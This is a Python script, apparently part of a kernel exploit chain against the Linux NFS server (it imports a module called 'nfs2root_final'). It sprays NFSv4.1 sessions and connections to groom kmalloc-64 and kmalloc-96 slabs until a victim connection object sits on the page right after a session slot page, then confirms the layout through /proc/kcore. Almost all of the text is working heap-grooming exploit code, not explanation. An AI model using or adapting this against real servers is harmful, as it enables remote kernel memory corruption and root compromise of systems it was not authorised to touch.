#!/usr/bin/env python3
"""probe_hunt.py -- force the victim conn into a fresh page right after the
victim's slot page (pcp ascending regime + exact kmalloc-64 boundary).

Recipe:
  * warm per-request transient caches;
  * align kmalloc-96 to a page boundary, then drain the pcp with a burst of
    many 42-slot sessions (each consumes exactly one fresh kmalloc-96 page,
    no frees) so the per-cpu page list is refilled by rmqueue_bulk and pops
    come back in ascending physical order;
  * align kmalloc-64 exactly: allocate conns until the cache creates a new
    slab, then 63 more while verifying no new slab appears (the last slab is
    full); the next kmalloc-64 allocation must allocate a fresh page;
  * create the victim: 42 slots (fresh page) then alloc_conn() (fresh page).
Then report the page delta with the /proc/kcore oracle and whether the conn
shares its page with other conns (freshness check).

usage: sudo python3 probe_hunt.py [host] [port] [drain]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402
from probe_adj import SE_SLOTS, scan              # noqa: E402
from probe_fresh import find_session, kc_conn_ok  # noqa: E402

VSLOTS = 42


def slabs(name):
    try:
        with open("/sys/kernel/slab/%s/slabs" % name) as fh:
            return int(fh.read().split()[0])
    except OSError:
        return -1


def main():
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    drain = int(sys.argv[3]) if len(sys.argv) > 3 else 400
    hunt = int(os.environ.get("NG_HUNT", "40"))

    nf = F.NFS(host, port)
    owner = b"hunt-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    r = nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 1)]))
    st, ops = F.walk(r)
    carrier = r[ops[0][2]:ops[0][2] + 16]
    csa = [0]
    sq = [0]

    def new_session(sl):
        csa[0] += 1
        r = nf.call(F.compound(b"", [F.create_session(clid, csa[0], F.CACHED, sl)]))
        st, o = F.walk(r)
        if not o or o[0][1]:
            raise RuntimeError("CREATE_SESSION(%d) failed (%s)" % (sl, st))
        return r[o[0][2]:o[0][2] + 16]

    socks = []

    def conn1():
        s = F.NFS(host, port)
        sq[0] += 1
        rr = s.call(F.compound(b"", [F.sequence(carrier, sq[0], 0, 0)]))
        st, o = F.walk(rr)
        if st != 0 or not o or o[0][1]:
            s.s.close()
            return False
        socks.append(s)
        return True

    for _ in range(8):
        sq[0] += 1
        nf.call(F.compound(b"", [F.sequence(carrier, sq[0], 0, 0)]))

    # align kmalloc-96 to a page boundary
    prev = slabs("kmalloc-96")
    for _ in range(3 * 42):
        new_session(1)
        cur = slabs("kmalloc-96")
        if cur > prev:
            break
        prev = cur
    for _ in range(41):
        new_session(1)

    # burst drain: many fresh kmalloc-96 pages, no frees
    s96 = slabs("kmalloc-96")
    for _ in range(drain):
        new_session(VSLOTS)
    print("[*] drained %d sessions (+%d kmalloc-96 slabs, kmalloc-64 %d)"
          % (drain, slabs("kmalloc-96") - s96, slabs("kmalloc-64")))

    kc = KCore()
    for it in range(hunt):
        # exact kmalloc-64 boundary (restart if interference creates a slab)
        ok = False
        for _attempt in range(6):
            prev = slabs("kmalloc-64")
            guard = 0
            while not conn1():
                raise RuntimeError("conn spray failed")
            guard += 1
            while slabs("kmalloc-64") == prev and guard < 4 * 64:
                if not conn1():
                    raise RuntimeError("conn spray failed")
                guard += 1
            start = slabs("kmalloc-64")
            filled = 0
            while filled < 63:
                if not conn1():
                    raise RuntimeError("conn spray failed")
                filled += 1
                if slabs("kmalloc-64") != start:
                    break
            if filled == 63 and slabs("kmalloc-64") == start:
                ok = True
                break
        if not ok:
            print("    it=%d: could not pin the kmalloc-64 boundary" % it)
            continue

        b64 = slabs("kmalloc-64")
        sid = new_session(VSLOTS)
        fresh64 = slabs("kmalloc-64") - b64
        if fresh64 <= 0:
            continue
        sess, head, _ = find_session(kc, sid)
        if sess is None:
            print("    it=%d fresh64=%d session not found" % (it, fresh64))
            continue
        slots = [struct.unpack("<Q", kc.read(sess + SE_SLOTS + 8 * i, 8))[0]
                 for i in range(VSLOTS)]
        pages = sorted(set(p & ~0xfff for p in slots))
        delta = ((head >> 12) - (max(pages) >> 12)) if head > 0xffff800000000000 else None
        cpage = head & ~0xfff
        raw = kc.read(cpage, 0x1000)
        onpage = sum(1 for o in range(0, 0x1000, 0x40)
                     if kc_conn_ok(raw[o:o + 0x40]))
        print("    it=%d fresh64=%d nslots=%d pages=%s conn=%#x delta=%s conns_on_page=%d"
              % (it, fresh64, len(slots), ",".join("%#x" % p for p in pages),
                 head, delta, onpage))
        if delta == 1:
            print("[+] ADJACENCY: conn page %#x directly follows slot page; "
                  "%d conn(s) on the page" % (cpage, onpage))
            return 0
    print("[!] no +1 in %d iterations" % hunt)
    return 5


if __name__ == "__main__":
    sys.exit(main())
